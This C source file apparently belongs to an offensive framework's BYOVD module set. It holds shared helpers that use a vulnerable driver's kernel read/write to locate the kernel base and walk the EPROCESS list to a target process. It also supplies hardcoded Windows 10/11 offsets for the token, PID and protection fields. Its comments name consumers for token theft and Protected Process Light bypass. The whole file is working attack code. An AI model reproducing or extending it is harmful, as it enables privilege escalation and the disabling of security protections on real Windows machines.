// kern_helpers.c - shared kernel R/W helpers used by every module that talks
// to the BYOVD driver.
//
// This file is *not* a module (no MODULE_INFO, no PRISM_ENTRY) and is not
// compiled as a standalone translation unit. Each module that needs the
// helpers (#include "kern_helpers.c" from byovd/, byovd.c, ppl_bypass.c,
// kernel_token.c, etc.) gets its own copy of the helpers and its own
// g_active_driver pointer in its own TU, so each module DLL links
// standalone — there is no link-time dependency between modules.

#include "byovd.h"
#include <psapi.h>
#include <winternl.h>
#pragma comment(lib, "psapi.lib")
#pragma comment(lib, "ntdll.lib")

// Definition of the driver ops the active BYOVD backend points at. Set by
// byovd's PRISM_ENTRY when the operator picks a backend (dbutil / rtcore);
// read by anything that needs kernel R/W (ppl_bypass, kernel_token, etc.).
// Declared extern in byovd.h so every module sees the same instance.
DRIVER_OPS* g_active_driver = NULL;

// ---- Kernel helpers ----

ULONG_PTR kern_get_kernel_base(void) {
    LPVOID drivers[1024];
    DWORD needed;
    if (!EnumDeviceDrivers(drivers, sizeof(drivers), &needed))
        return 0;
    // First entry is ntoskrnl
    return (ULONG_PTR)drivers[0];
}

// Walk EPROCESS list to find target process
ULONG_PTR kern_get_eprocess(DWORD pid) {
    if (!g_active_driver) return 0;

    // Get System EPROCESS via PsInitialSystemProcess export from ntoskrnl.
    ULONG_PTR kbase = kern_get_kernel_base();
    if (!kbase) return 0;

    HMODULE hNtos = LoadLibraryExA("ntoskrnl.exe", NULL, DONT_RESOLVE_DLL_REFERENCES);
    if (!hNtos) return 0;

    ULONG_PTR pPsInitial = (ULONG_PTR)GetProcAddress(hNtos, "PsInitialSystemProcess");
    if (!pPsInitial) { FreeLibrary(hNtos); return 0; }

    ULONG_PTR offset = pPsInitial - (ULONG_PTR)hNtos;
    FreeLibrary(hNtos);

    ULONG_PTR system_eprocess_ptr = kbase + offset;
    ULONG_PTR system_eprocess = 0;
    if (!g_active_driver->read(system_eprocess_ptr, &system_eprocess, sizeof(system_eprocess)))
        return 0;

    if (pid == 4) return system_eprocess;

    // Walk ActiveProcessLinks
    ULONG_PTR links_offset = kern_get_eprocess_activelinks_offset();
    ULONG_PTR pid_offset = kern_get_eprocess_pid_offset();
    ULONG_PTR current = system_eprocess;
    ULONG_PTR first = current;

    do {
        ULONG_PTR epid = 0;
        g_active_driver->read(current + pid_offset, &epid, sizeof(epid));
        if ((DWORD)epid == pid)
            return current;

        ULONG_PTR flink = 0;
        g_active_driver->read(current + links_offset, &flink, sizeof(flink));
        current = flink - links_offset;
    } while (current != first && current != 0);

    return 0;
}

// Windows version-dependent offsets for EPROCESS fields
// These cover Win10 1809+ through Win11 23H2
DWORD kern_get_os_build(void) {
    OSVERSIONINFOW os = { 0 };
    os.dwOSVersionInfoSize = sizeof(os);

    typedef NTSTATUS(WINAPI* RtlGetVersion_t)(OSVERSIONINFOW*);
    RtlGetVersion_t pRtlGetVersion = (RtlGetVersion_t)(void*)GetProcAddress(
        GetModuleHandleA("ntdll.dll"), "RtlGetVersion");
    if (pRtlGetVersion) pRtlGetVersion(&os);
    return os.dwBuildNumber;
}

ULONG_PTR kern_get_eprocess_token_offset(void) {
    DWORD build = kern_get_os_build();
    if (build >= 22621) return 0x4B8; // Win11 22H2+
    if (build >= 22000) return 0x4B8; // Win11 21H2
    if (build >= 19041) return 0x4B8; // Win10 2004+
    if (build >= 17763) return 0x360; // Win10 1809
    return 0x360;
}

ULONG_PTR kern_get_eprocess_activelinks_offset(void) {
    DWORD build = kern_get_os_build();
    if (build >= 22621) return 0x448;
    if (build >= 22000) return 0x448;
    if (build >= 19041) return 0x448;
    if (build >= 17763) return 0x2F0;
    return 0x2F0;
}

ULONG_PTR kern_get_eprocess_pid_offset(void) {
    DWORD build = kern_get_os_build();
    if (build >= 22621) return 0x440;
    if (build >= 22000) return 0x440;
    if (build >= 19041) return 0x440;
    if (build >= 17763) return 0x2E8;
    return 0x2E8;
}

ULONG_PTR kern_get_eprocess_protection_offset(void) {
    DWORD build = kern_get_os_build();
    if (build >= 22621) return 0x87A;
    if (build >= 22000) return 0x87A;
    if (build >= 19041) return 0x87A;
    if (build >= 17763) return 0x6FA;
    return 0x6FA;
}
